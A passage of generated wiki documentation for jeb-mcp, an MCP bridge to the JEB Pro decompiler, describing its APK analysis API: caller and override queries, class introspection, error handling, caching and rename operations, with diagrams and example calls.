    Client->>Plugin: "get_method_callers(filepath, method_sig)"
    Plugin->>JEB: "getOrLoadApk(filepath)"
    JEB->>APK: "Load/retrieve artifact"
    APK-->>JEB: "IApkUnit"
    JEB-->>Plugin: "apk unit"
    
    Plugin->>JEB: "apk.getDex()"
    JEB-->>Plugin: "IDexUnit (codeUnit)"
    
    Plugin->>JEB: "codeUnit.getMethod(method_signature)"
    JEB-->>Plugin: "IMethod"
    
    Plugin->>Plugin: "Create ActionXrefsData()"
    Plugin->>Plugin: "Create ActionContext<br/>(Actions.QUERY_XREFS)"
    
    Plugin->>JEB: "codeUnit.prepareExecution(context, data)"
    JEB->>JEB: "Analyze cross-references"
    JEB-->>Plugin: "true (success)"
    
    Plugin->>Plugin: "Extract addresses and details"
    Plugin-->>Client: "list[(address, detail)]"
```

**Diagram**: Sequence diagram showing JEB API interaction for cross-reference queries

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:597-627]()

### Return Value Structure

The method returns a list of tuples where each tuple contains:
- **address** (str): The signature or address where the method is called
- **detail** (str): Additional context about the call (e.g., call type, instruction)

Example return value:
```python
[
    ("Lcom/example/MainActivity;->onCreate(Landroid/os/Bundle;)V", "invoke-virtual"),
    ("Lcom/example/Helper;->processData()V", "invoke-static")
]
```

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:620-626]()

---

## Method Override Analysis

### Method Signature

```python
get_method_overrides(
    filepath: str,
    method_signature: str
) -> list[(str, str)]
```

**Parameters**:
- `filepath`: Absolute path to the APK file
- `method_signature`: Fully-qualified method signature

**Returns**: List of tuples containing `(address, detail)` pairs representing each override

### Implementation Details

The override analysis follows a nearly identical pattern to caller analysis, but uses `Actions.QUERY_OVERRIDES` instead:

```mermaid
graph LR
    Method["IMethod object"]
    Data["ActionOverridesData"]
    Context["ActionContext<br/>(Actions.QUERY_OVERRIDES)"]
    Execute["codeUnit.prepareExecution()"]
    Results["getAddresses() + getDetails()"]
    
    Method --> Data
    Method --> Context
    Data --> Execute
    Context --> Execute
    Execute --> Results
```

**Diagram**: ActionOverridesData processing flow

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:630-656]()

### Key Differences from Caller Analysis

| Aspect | Callers | Overrides |
|--------|---------|-----------|
| Action Type | `Actions.QUERY_XREFS` | `Actions.QUERY_OVERRIDES` |
| Data Structure | `ActionXrefsData` | `ActionOverridesData` |
| Purpose | Find where method is called | Find subclass implementations |
| Import | Line 14 | Line 12 |

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:10-15](), [jeb-mcp/src/jeb_mcp/MCP.py:615](), [jeb-mcp/src/jeb_mcp/MCP.py:648]()

### Use Case: Polymorphism Analysis

Override information is critical for understanding polymorphic behavior in Android applications. For example, finding all implementations of `onCreate()` in Activity subclasses or all implementations of interface methods.

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:137-151]()

---

## Class Hierarchy Analysis

### Superclass Retrieval

```python
get_superclass(
    filepath: str,
    class_signature: str
) -> str
```

**Parameters**:
- `filepath`: Absolute path to the APK file
- `class_signature`: Fully-qualified class signature (e.g., `Lcom/abc/Foo;`)

**Returns**: The superclass signature as a string, or `None` if the class has no superclass

### Interface Retrieval

```python
get_interfaces(
    filepath: str,
    class_signature: str
) -> list[str]
```

**Parameters**:
- `filepath`: Absolute path to the APK file
- `class_signature`: Fully-qualified class signature

**Returns**: List of interface signatures implemented by the class

### Implementation Architecture

```mermaid
graph TB
    subgraph "get_superclass Flow"
        SC1["getOrLoadApk(filepath)"]
        SC2["apk.getDex()"]
        SC3["codeUnit.getClass(class_signature)"]
        SC4["clazz.getSupertypeSignature(True)"]
        
        SC1 --> SC2
        SC2 --> SC3
        SC3 --> SC4
    end
    
    subgraph "get_interfaces Flow"
        IF1["getOrLoadApk(filepath)"]
        IF2["apk.getDex()"]
        IF3["codeUnit.getClass(class_signature)"]
        IF4["clazz.getInterfaceSignatures(True)"]
        IF5["Extract to list"]
        
        IF1 --> IF2
        IF2 --> IF3
        IF3 --> IF4
        IF4 --> IF5
    end
```

**Diagram**: Class hierarchy query implementations

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:658-694]()

### JEB Class API Methods

Both methods use the `IClass` interface from JEB's DEX unit API:

| Method | Return Type | Parameter | Purpose |
|--------|-------------|-----------|---------|
| `getSupertypeSignature(boolean)` | `String` | `true` = fully qualified | Get parent class |
| `getInterfaceSignatures(boolean)` | `String[]` | `true` = fully qualified | Get all interfaces |

The boolean parameter controls whether signatures are returned in fully-qualified format. The system always passes `true` to ensure consistency with other API methods.

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:672](), [jeb-mcp/src/jeb_mcp/MCP.py:690]()

### Array Conversion Pattern

The `get_interfaces` method includes an explicit array-to-list conversion:

```python
interfaces = []
interfaces_array = clazz.getInterfaceSignatures(True)
for interface in interfaces_array:
    interfaces.append(interface)
return interfaces
```

This conversion is necessary because JEB's Java API returns a Java array, which must be converted to a Python list for JSON serialization in the JSON-RPC response.

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:689-694]()

---

## Error Handling

### Common Error Conditions

All analysis methods implement consistent error handling patterns:

```mermaid
graph TD
    Input["Method Called"]
    ValidateParams["Validate filepath and signature"]
    LoadAPK["getOrLoadApk(filepath)"]
    GetDex["Get DEX unit"]
    GetItem["Get method/class"]
    Execute["Perform analysis"]
    Return["Return results"]
    
    Input --> ValidateParams
    ValidateParams -->|"Empty params"| ReturnNone["Return None"]
    ValidateParams -->|"Valid"| LoadAPK
    LoadAPK -->|"Fails"| ReturnNone
    LoadAPK -->|"Success"| GetDex
    GetDex --> GetItem
    GetItem -->|"Not found"| RaiseException["Raise Exception<br/>(for callers/overrides)<br/>or Return None"]
    GetItem -->|"Found"| Execute
    Execute --> Return
```

**Diagram**: Error handling flow in analysis methods

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:603-604](), [jeb-mcp/src/jeb_mcp/MCP.py:614](), [jeb-mcp/src/jeb_mcp/MCP.py:660-661]()

### Exception vs None Return

The methods use different error handling strategies:

| Method | Not Found Behavior | Rationale |
|--------|-------------------|-----------|
| `get_method_callers` | Raises `Exception` | Line 614 |
| `get_method_overrides` | Raises `Exception` | Line 647 |
| `get_superclass` | Returns `None` | Line 670 |
| `get_interfaces` | Returns `None` | Line 687 |

Analysis operations (callers/overrides) raise exceptions because they require a valid method to analyze. Hierarchy queries return `None` because absence of a superclass or interfaces is a valid state (e.g., `java.lang.Object` has no superclass).

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:614](), [jeb-mcp/src/jeb_mcp/MCP.py:647](), [jeb-mcp/src/jeb_mcp/MCP.py:670](), [jeb-mcp/src/jeb_mcp/MCP.py:687]()

---

## Integration with JEB Actions System

### Action-Based Architecture

JEB Pro uses an action-based system for complex queries. The analysis methods wrap two specific actions:

```mermaid
graph LR
    subgraph "JEB Actions System"
        XREFS["Actions.QUERY_XREFS"]
        OVERRIDES["Actions.QUERY_OVERRIDES"]
    end
    
    subgraph "Data Containers"
        XREF_DATA["ActionXrefsData"]
        OVERRIDE_DATA["ActionOverridesData"]
    end
    
    subgraph "Execution"
        CONTEXT["ActionContext"]
        PREPARE["prepareExecution()"]
    end
    
    XREFS --> XREF_DATA
    OVERRIDES --> OVERRIDE_DATA
    XREF_DATA --> CONTEXT
    OVERRIDE_DATA --> CONTEXT
    CONTEXT --> PREPARE
```

**Diagram**: JEB Actions system integration points

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:10-15](), [jeb-mcp/src/jeb_mcp/MCP.py:615-618](), [jeb-mcp/src/jeb_mcp/MCP.py:648-650]()

### ActionContext Construction

The `ActionContext` constructor requires four parameters:

1. **unit**: The code unit being analyzed (IDexUnit)
2. **actionType**: The action constant (e.g., `Actions.QUERY_XREFS`)
3. **itemId**: The item ID of the method or class
4. **anchor**: Additional context (typically `None`)

Example from `get_method_callers`:
```python
actionContext = ActionContext(
    codeUnit, 
    Actions.QUERY_XREFS, 
    method.getItemId(), 
    None
)
```

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:616-618]()

---

## Performance Considerations

### Caching and APK Management

All analysis methods use `getOrLoadApk()` which implements a 10-APK FIFO cache. This means:

- **First call**: APK is loaded and analyzed by JEB (expensive)
- **Subsequent calls**: APK is retrieved from cache (fast)
- **11th different APK**: Oldest APK is unloaded from memory

For call graph analysis workflows, this cache significantly improves performance when analyzing multiple methods in the same APK.

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:361-403]()

### Analysis Complexity

The computational cost varies by operation:

| Operation | Complexity | Reason |
|-----------|------------|--------|
| `get_method_callers` | High | Requires full cross-reference analysis |
| `get_method_overrides` | Medium | Scans class hierarchy |
| `get_superclass` | Low | Direct class metadata lookup |
| `get_interfaces` | Low | Direct class metadata lookup |

**Sources**: Documentation inference from implementation patterns

---

## Usage Patterns

### Typical Analysis Workflow

```mermaid
sequenceDiagram
    participant Client
    participant API as "jebmcp API"
    
    Note over Client,API: "Step 1: Find entry point"
    Client->>API: "get_all_exported_activities(apk_path)"
    API-->>Client: "['com.example.MainActivity', ...]"
    
    Note over Client,API: "Step 2: Get class hierarchy"
    Client->>API: "get_superclass(apk_path, class_sig)"
    API-->>Client: "'Landroid/app/Activity;'"
    
    Client->>API: "get_interfaces(apk_path, class_sig)"
    API-->>Client: "['Lcom/example/ICallback;']"
    
    Note over Client,API: "Step 3: Find interesting methods"
    Client->>API: "get_class_methods(apk_path, class_sig)"
    API-->>Client: "['Lcom/example/Foo;->bar()V', ...]"
    
    Note over Client,API: "Step 4: Trace usage"
    Client->>API: "get_method_callers(apk_path, method_sig)"
    API-->>Client: "[('Lcom/...;->...()V', 'invoke-virtual')]"
    
    Note over Client,API: "Step 5: Check polymorphism"
    Client->>API: "get_method_overrides(apk_path, method_sig)"
    API-->>Client: "[('Lcom/example/SubClass;->bar()V', '...')]"
```

**Diagram**: Common code analysis workflow combining multiple API methods

**Sources**: Use case inference from API design

### Call Graph Reconstruction

To build a complete call graph for a method:

1. Call `get_method_callers()` to find direct callers
2. For each caller method signature, repeat step 1 (recursive)
3. Use `get_method_overrides()` to find polymorphic variations
4. Combine results to build a complete graph

This pattern is useful for security analysis (finding paths to sensitive APIs) and understanding code execution flows.

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:120-151]()

---

# Page: Class Introspection

# Class Introspection

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)
- [jeb-mcp/src/jeb_mcp/server_generated.py](jeb-mcp/src/jeb_mcp/server_generated.py)

</details>



This page documents the four methods that retrieve structural information about classes in an APK: `get_superclass`, `get_interfaces`, `get_class_methods`, and `get_class_fields`. These methods enable analysis of class hierarchies, implemented interfaces, and member declarations without requiring full decompilation.

For information about decompiling entire classes or methods, see [Code Decompilation](#4.3). For information about analyzing method call relationships and overrides, see [Code Analysis and Navigation](#4.4).

---

## Overview

Class introspection methods provide metadata about class structure. These operations are faster than full decompilation and are useful for:

- Understanding class hierarchies and inheritance relationships
- Discovering which interfaces a class implements
- Listing all methods available in a class
- Listing all fields declared in a class
- Building call graphs and dependency maps

All four methods follow the same parameter pattern: they require an absolute file path to the APK and a fully-qualified class signature in Java-style internal format (e.g., `Lcom/abc/Foo;`). For details on signature format, see [Signature Format Reference](#4.7).

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:658-740](), [jeb-mcp/src/jeb_mcp/server_generated.py:154-207]()

---

## Method Reference

### get_superclass

Retrieves the immediate superclass signature for the specified class.

**Function Signature:**
```python
def get_superclass(
    filepath: str,  # Absolute path to APK file
    class_signature: str  # e.g., "Lcom/abc/Foo;"
) -> str | None
```

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:658-672]()

**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:154-165]()

**Parameters:**

| Parameter | Type | Description |
|-----------|------|-------------|
| `filepath` | `str` | Absolute path to the APK file |
| `class_signature` | `str` | Fully-qualified class signature (e.g., `Lcom/abc/Foo;`) |

**Returns:** The fully-qualified signature of the superclass (e.g., `Ljava/lang/Object;`), or `None` if the class is not found.

**Implementation Details:**

The method uses JEB's `IClass.getSupertypeSignature(True)` API to retrieve the superclass. The `True` parameter indicates that generic type information should be included if available.

**Example Usage:**

```python
# Get superclass of an Activity
superclass = get_superclass(
    "/path/to/app.apk",
    "Lcom/example/MainActivity;"
)
# Returns: "Landroid/app/Activity;"
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:658-672](), [jeb-mcp/src/jeb_mcp/server_generated.py:154-165]()

---

### get_interfaces

Retrieves all interfaces implemented by the specified class.

**Function Signature:**
```python
def get_interfaces(
    filepath: str,  # Absolute path to APK file
    class_signature: str  # e.g., "Lcom/abc/Foo;"
) -> list[str]
```

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:675-694]()

**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:168-179]()

**Parameters:**

| Parameter | Type | Description |
|-----------|------|-------------|
| `filepath` | `str` | Absolute path to the APK file |
| `class_signature` | `str` | Fully-qualified class signature (e.g., `Lcom/abc/Foo;`) |

**Returns:** A list of fully-qualified interface signatures, or `None` if the class is not found. Returns an empty list if the class implements no interfaces.

**Implementation Details:**

The method calls `IClass.getInterfaceSignatures(True)` to retrieve a Java array of interface signatures, then converts it to a Python list. The `True` parameter includes generic type information.

**Example Usage:**

```python
# Get interfaces of a custom class
interfaces = get_interfaces(
    "/path/to/app.apk",
    "Lcom/example/MyService;"
)
# Returns: ["Ljava/lang/Runnable;", "Ljava/io/Serializable;"]
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:675-694](), [jeb-mcp/src/jeb_mcp/server_generated.py:168-179]()

---

### get_class_methods

Retrieves signatures of all methods declared in the specified class.

**Function Signature:**
```python
def get_class_methods(
    filepath: str,  # Absolute path to APK file
    class_signature: str  # e.g., "Lcom/abc/Foo;"
) -> list[str]
```

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:697-717]()

**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:182-193]()

**Parameters:**

| Parameter | Type | Description |
|-----------|------|-------------|
| `filepath` | `str` | Absolute path to the APK file |
| `class_signature` | `str` | Fully-qualified class signature (e.g., `Lcom/abc/Foo;`) |

**Returns:** A list of fully-qualified method signatures (e.g., `Lcom/abc/Foo;->bar(I)V`), or `None` if the class is not found. Returns an empty list if the class has no methods.

**Implementation Details:**

The method retrieves the method list via `IClass.getMethods()`, then iterates through the collection and calls `IMethod.getSignature(True)` on each method. The `True` parameter includes generic type information in signatures.

**Example Usage:**

```python
# Get all methods in a class
methods = get_class_methods(
    "/path/to/app.apk",
    "Lcom/example/MainActivity;"
)
# Returns: [
#     "Lcom/example/MainActivity;->onCreate(Landroid/os/Bundle;)V",
#     "Lcom/example/MainActivity;->onResume()V",
#     "Lcom/example/MainActivity;->setupUI()V"
# ]
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:697-717](), [jeb-mcp/src/jeb_mcp/server_generated.py:182-193]()

---

### get_class_fields

Retrieves signatures of all fields declared in the specified class.

**Function Signature:**
```python
def get_class_fields(
    filepath: str,  # Absolute path to APK file
    class_signature: str  # e.g., "Lcom/abc/Foo;"
) -> list[str]
```

**Implementation:** [jeb-mcp/src/jeb_mcp/MCP.py:720-740]()

**Tool Definition:** [jeb-mcp/src/jeb_mcp/server_generated.py:196-207]()

**Parameters:**

| Parameter | Type | Description |
|-----------|------|-------------|
| `filepath` | `str` | Absolute path to the APK file |
| `class_signature` | `str` | Fully-qualified class signature (e.g., `Lcom/abc/Foo;`) |

**Returns:** A list of fully-qualified field signatures (e.g., `Lcom/abc/Foo;->flag1:Z`), or `None` if the class is not found. Returns an empty list if the class has no fields.

**Implementation Details:**

The method retrieves the field list via `IClass.getFields()`, then iterates through the collection and calls `IField.getSignature(True)` on each field. The `True` parameter includes generic type information in signatures.

**Example Usage:**

```python
# Get all fields in a class
fields = get_class_fields(
    "/path/to/app.apk",
    "Lcom/example/ConfigManager;"
)
# Returns: [
#     "Lcom/example/ConfigManager;->apiKey:Ljava/lang/String;",
#     "Lcom/example/ConfigManager;->timeout:I",
#     "Lcom/example/ConfigManager;->enabled:Z"
# ]
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:720-740](), [jeb-mcp/src/jeb_mcp/server_generated.py:196-207]()

---

## Data Flow Diagram

The following diagram illustrates how class introspection methods flow through the system layers:

```mermaid
sequenceDiagram
    participant Client as "AI Client"
    participant FastMCP as "FastMCP Server<br/>(server_generated.py)"
    participant JSONRPC as "JSON-RPC Handler<br/>(MCP.py)"
    participant JEB as "JEB Core APIs<br/>(IClass, IMethod, IField)"
    
    Note over Client,JEB: Example: get_class_methods request
    
    Client->>FastMCP: MCP tool call<br/>get_class_methods(filepath, class_sig)
    activate FastMCP
    
    FastMCP->>JSONRPC: HTTP POST /mcp<br/>{"method": "get_class_methods", "params": [...]}
    activate JSONRPC
    
    JSONRPC->>JSONRPC: rpc_registry.dispatch()<br/>Call @jsonrpc function
    
    JSONRPC->>JSONRPC: getOrLoadApk(filepath)<br/>Load/cache APK
    
    JSONRPC->>JEB: apk.getDex()<br/>Get IDexUnit
    
    JSONRPC->>JEB: codeUnit.getClass(class_signature)<br/>Retrieve IClass
    
    JSONRPC->>JEB: clazz.getMethods()<br/>Get method collection
    
    loop For each method
        JSONRPC->>JEB: method.getSignature(True)
        JEB-->>JSONRPC: Method signature string
    end
    
    JEB-->>JSONRPC: List of method signatures
    
    JSONRPC-->>FastMCP: JSON-RPC response<br/>{"result": ["Lcom/...", "Lcom/..."]}
    deactivate JSONRPC
    
    FastMCP-->>Client: MCP response<br/>List of signatures
    deactivate FastMCP
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:697-740](), [jeb-mcp/src/jeb_mcp/server_generated.py:182-207]()

---

## JEB API Integration

This diagram shows the mapping between jebmcp introspection methods and the underlying JEB Core APIs:

```mermaid
graph TB
    subgraph "FastMCP Tools (server_generated.py)"
        T1["get_superclass()"]
        T2["get_interfaces()"]
        T3["get_class_methods()"]
        T4["get_class_fields()"]
    end
    
    subgraph "MCP.py @jsonrpc Methods"
        M1["@jsonrpc<br/>get_superclass()"]
        M2["@jsonrpc<br/>get_interfaces()"]
        M3["@jsonrpc<br/>get_class_methods()"]
        M4["@jsonrpc<br/>get_class_fields()"]
    end
    
    subgraph "JEB Core APIs"
        J1["IApkUnit.getDex()"]
        J2["IDexUnit.getClass()"]
        J3["IClass.getSupertypeSignature()"]
        J4["IClass.getInterfaceSignatures()"]
        J5["IClass.getMethods()"]
        J6["IClass.getFields()"]
        J7["IMethod.getSignature()"]
        J8["IField.getSignature()"]
    end
    
    T1 --> M1
    T2 --> M2
    T3 --> M3
    T4 --> M4
    
    M1 --> J1
    M1 --> J2
    M1 --> J3
    
    M2 --> J1
    M2 --> J2
    M2 --> J4
    
    M3 --> J1
    M3 --> J2
    M3 --> J5
    M3 --> J7
    
    M4 --> J1
    M4 --> J2
    M4 --> J6
    M4 --> J8
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:658-740]()

---

## Common Implementation Pattern

All four introspection methods follow the same implementation pattern:

```mermaid
flowchart TD
    Start["Method invoked with<br/>filepath + class_signature"]
    ValidateInput{"filepath and<br/>class_signature<br/>not empty?"}
    ReturnNone1["Return None"]
    LoadAPK["getOrLoadApk(filepath)<br/>Returns IApkUnit"]
    CheckAPK{"APK loaded<br/>successfully?"}
    ReturnNone2["Return None"]
    GetDex["apk.getDex()<br/>Returns IDexUnit"]
    GetClass["codeUnit.getClass(class_signature)<br/>Returns IClass"]
    CheckClass{"Class found?"}
    ReturnNone3["Return None"]
    CallAPI["Call specific IClass API:<br/>- getSupertypeSignature()<br/>- getInterfaceSignatures()<br/>- getMethods()<br/>- getFields()"]
    ProcessResult["Process result:<br/>- Extract signatures<br/>- Convert to list<br/>- Return data"]
    End["Return result"]
    
    Start --> ValidateInput
    ValidateInput -->|No| ReturnNone1
    ValidateInput -->|Yes| LoadAPK
    LoadAPK --> CheckAPK
    CheckAPK -->|No| ReturnNone2
    CheckAPK -->|Yes| GetDex
    GetDex --> GetClass
    GetClass --> CheckClass
    CheckClass -->|No| ReturnNone3
    CheckClass -->|Yes| CallAPI
    CallAPI --> ProcessResult
    ProcessResult --> End
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:658-740]()

---

## Error Handling

All introspection methods return `None` under the following conditions:

| Condition | Return Value | Cause |
|-----------|--------------|-------|
| Empty filepath parameter | `None` | Validation check at method entry ([MCP.py:660,677,699,722]()) |
| Empty class_signature parameter | `None` | Validation check at method entry ([MCP.py:660,677,699,722]()) |
| APK fails to load | `None` | `getOrLoadApk()` returns `None` ([MCP.py:664,681,703,726]()) |
| Class not found in DEX | `None` | `codeUnit.getClass()` returns `None` ([MCP.py:670,686,708,730]()) |

When a valid class is found but has no members:

| Method | Return Value | Explanation |
|--------|--------------|-------------|
| `get_superclass` | Superclass signature | All classes have a superclass (minimum `Ljava/lang/Object;`) |
| `get_interfaces` | Empty list `[]` | Class implements no interfaces |
| `get_class_methods` | Empty list `[]` | Class declares no methods |
| `get_class_fields` | Empty list `[]` | Class declares no fields |

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:658-740]()

---

## Signature Format

All methods in this section use Java-style internal signatures for class identification. The format follows these rules:

| Element | Format | Example |
|---------|--------|---------|
| Class signature | `L<package>/<class>;` | `Lcom/example/MainActivity;` |
| Inner class | `L<package>/<outer>$<inner>;` | `Lcom/example/Outer$Inner;` |

For method and field signatures returned by `get_class_methods` and `get_class_fields`, see [Signature Format Reference](#4.7).

**Example class signatures:**
- Standard class: `Lcom/example/MyClass;`
- Android Activity: `Landroid/app/Activity;`
- Java standard library: `Ljava/lang/String;`
- Inner class: `Lcom/example/MainActivity$ClickListener;`

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:154-207]()

---

## Performance Considerations

Class introspection methods are significantly faster than full decompilation because they only extract metadata from the DEX file structure without performing control flow analysis or generating source code.

**APK Caching:**

All methods use the `getOrLoadApk()` function ([MCP.py:361-403]()), which maintains a FIFO cache of up to 10 loaded APKs ([MCP.py:355]()). This means:

- First call to any method on a new APK: slow (APK must be loaded)
- Subsequent calls on the same APK: fast (APK is cached in memory)
- After 10 different APKs are loaded: oldest APK is unloaded ([MCP.py:380-390]())

**Method Performance Characteristics:**

| Method | Complexity | Notes |
|--------|-----------|-------|
| `get_superclass` | O(1) | Single field lookup |
| `get_interfaces` | O(n) | n = number of interfaces |
| `get_class_methods` | O(m) | m = number of methods |
| `get_class_fields` | O(f) | f = number of fields |

For large classes with hundreds of methods, consider retrieving only the specific method signatures needed rather than the full list.

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:355-403]()

---

## Usage Examples

### Example 1: Building a Class Hierarchy

```python
# Trace the inheritance chain of a class
def get_class_hierarchy(apk_path, class_sig):
    hierarchy = [class_sig]
    current = class_sig
    
    while current:
        superclass = get_superclass(apk_path, current)
        if superclass and superclass != "Ljava/lang/Object;":
            hierarchy.append(superclass)
            current = superclass
        else:
            break
    
    return hierarchy

# Usage
hierarchy = get_class_hierarchy(
    "/path/to/app.apk",
    "Lcom/example/CustomActivity;"
)
# Returns: [
#     "Lcom/example/CustomActivity;",
#     "Lcom/example/BaseActivity;",
#     "Landroid/app/Activity;"
# ]
```

### Example 2: Finding All Public Methods

```python
# Get all methods, then filter for public ones by decompiling
def find_public_methods(apk_path, class_sig):
    methods = get_class_methods(apk_path, class_sig)
    public_methods = []
    
    for method_sig in methods:
        # Decompile to check modifiers
        code = get_method_decompiled_code(apk_path, method_sig)
        if code and "public " in code.split("\n")[0]:
            public_methods.append(method_sig)
    
    return public_methods
```

### Example 3: Class Interface Analysis

```python
# Check if a class implements a specific interface
def implements_interface(apk_path, class_sig, target_interface):
    interfaces = get_interfaces(apk_path, class_sig)
    return target_interface in interfaces

# Usage
is_runnable = implements_interface(
    "/path/to/app.apk",
    "Lcom/example/BackgroundTask;",
    "Ljava/lang/Runnable;"
)
```

**Sources:** [jeb-mcp/src/jeb_mcp/MCP.py:658-740](), [jeb-mcp/src/jeb_mcp/server_generated.py:154-207]()

---

## Related API Methods

Class introspection methods are often used in combination with other API methods:

| Related Method | Section | Use Case |
|----------------|---------|----------|
| `get_class_decompiled_code` | [4.3](#4.3) | After listing methods, decompile the entire class |
| `get_method_decompiled_code` | [4.3](#4.3) | After listing methods, decompile specific methods |
| `get_method_callers` | [4.4](#4.4) | After finding methods, trace their callers |
| `get_method_overrides` | [4.4](#4.4) | After finding methods, find overriding implementations |
| `rename_class_name` | [4.6](#4.6) | After analyzing structure, rename for clarity |
| `rename_method_name` | [4.6](#4.6) | After listing methods, rename for readability |
| `rename_class_field` | [4.6](#4.6) | After listing fields, rename for understanding |

**Sources:** [jeb-mcp/src/jeb_mcp/server_generated.py:1-303]()

---

# Page: Refactoring Operations

# Refactoring Operations

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)
- [jeb-mcp/src/jeb_mcp/server_generated.py](jeb-mcp/src/jeb_mcp/server_generated.py)

</details>



This page documents the three write operations available in the jebmcp API: `rename_class_name`, `rename_method_name`, and `rename_class_field`. These methods modify the JEB Pro database representation of an APK to improve code readability during reverse engineering.

**Scope**: This page covers only the mutation operations. For read-only analysis operations, see [Code Analysis and Navigation](#4.4) and [Class Introspection](#4.5). For signature format requirements, see [Signature Format Reference](#4.7).

## Overview

The jebmcp system provides three refactoring operations that allow programmatic renaming of code elements within a loaded APK:

| Method | Purpose | Mutates |
|--------|---------|---------|
| `rename_class_name` | Changes a class's simple name | `IClass` instance |
| `rename_method_name` | Changes a method's name within a class | `IMethod` instance |
| `rename_class_field` | Changes a field's name within a class | `IField` instance |

These are the **only write operations** in the entire API surface. All other 13 methods are read-only. The refactoring operations modify JEB Pro's internal database but do not alter the original APK file on disk.

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:743-811](), [jeb-mcp/src/jeb_mcp/server_generated.py:210-302]()

## Architecture and Data Flow

The following diagram shows how rename operations flow from the MCP client through the FastMCP server to the JEB Pro plugin:

```mermaid
sequenceDiagram
    participant Client as "MCP Client<br/>(RooCode/Cline)"
    participant FastMCP as "FastMCP Server<br/>server.py"
    participant Plugin as "MCP.py Plugin<br/>@jsonrpc methods"
    participant JEB as "JEB APIs<br/>IClass/IMethod/IField"
    
    Client->>FastMCP: "rename_class_name(filepath, sig, name)"
    FastMCP->>Plugin: "HTTP POST /mcp<br/>JSON-RPC 2.0"
    Plugin->>Plugin: "getOrLoadApk(filepath)"
    Plugin->>Plugin: "codeUnit.getClass(class_signature)"
    Plugin->>JEB: "clazz.setName(new_class_name)"
    JEB-->>Plugin: "void (success)"
    Plugin-->>FastMCP: "{result: true}"
    FastMCP-->>Client: "Boolean success"
    
    Note over Client,JEB: "Similar flow for rename_method_name and rename_class_field"
```

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:743-811](), [jeb-mcp/src/jeb_mcp/server_generated.py:210-302]()

## Common Parameters and Patterns

All three refactoring operations share a common parameter structure:

### Required Parameters

| Parameter | Type | Description | Example |
|-----------|------|-------------|---------|
| `filepath` | `str` | Absolute path to APK file | `/path/to/app.apk` |
| `class_signature` | `str` | Fully-qualified class signature | `Lcom/example/App;` |
| Additional signature | `str` | Method or field signature (varies) | `Lcom/example/App;->onCreate()V` |
| New name | `str` | Simple name without package/type info | `MyRenamedClass` |

### Signature Format Requirements

All refactoring operations require **Java-style internal addresses** for identification:

- **Class signature**: `Lcom/abc/Foo;` (type signature with semicolon)
- **Method signature**: `Lcom/abc/Foo;->bar(I[JLjava/Lang/String;)V` (includes parameter and return types)
- **Field signature**: `Lcom/abc/Foo;->flag1:Z` (includes field type)

The new name parameters accept **only the simple name**:
- For classes: `MyNewClass` (not `Lcom/abc/MyNewClass;`)
- For methods: `myNewMethod` (not `myNewMethod(I)V`)
- For fields: `myNewField` (not `myNewField:Z`)

**Sources**: [jeb-mcp/src/jeb_mcp/server_generated.py:210-302]()

### Return Values

All refactoring operations return `bool`:
- `True`: Operation completed successfully
- `False`: Operation failed (e.g., class/method/field not found, invalid filepath)

The implementation does **not raise exceptions** for not-found errors; it returns `False` instead.

**Sources**: [jeb-mcp/src/jeb_mcp/MCP.py:745-747](), [jeb-mcp/src/jeb_mcp/MCP.py:766-768](), [jeb-mcp/src/jeb_mcp/MCP.py:791-793]()

## Method Implementations

### rename_class_name

```python
def rename_class_name(filepath, class_signature, new_class_name) -> bool
```

Renames a class in the loaded APK by changing its simple name while preserving the package structure.

**Parameters**:
- `filepath`: Full absolute path to the APK file
- `class_signature`: Fully-qualified class signature (e.g., `Lcom/example/MainActivity;`)
- `new_class_name`: New simple class name without package (e.g., `LaunchActivity`)

**Implementation Details**:

```mermaid
flowchart TD
    Start["rename_class_name called"] --> Load["getOrLoadApk(filepath)"]
    Load --> CheckAPK{"apk is None?"}
    CheckAPK -->|Yes| RetFalse1["return False"]
    CheckAPK -->|No| GetDex["codeUnit = apk.getDex()"]
    GetDex --> GetClass["clazz = codeUnit.getClass(class_signature)"]
    GetClass --> CheckClass{"clazz is None?"}
    CheckClass -->|Yes| RetFalse2["return False"]
    CheckClass -->|No| Rename["clazz.setName(new_class_name)"]
    Rename --> RetTrue["return True"]
```

**JEB API Usage**:
- [jeb-mcp/src/jeb_mcp/MCP.py:752-758]() - Retrieves `IClass` via `codeUnit.getClass()`
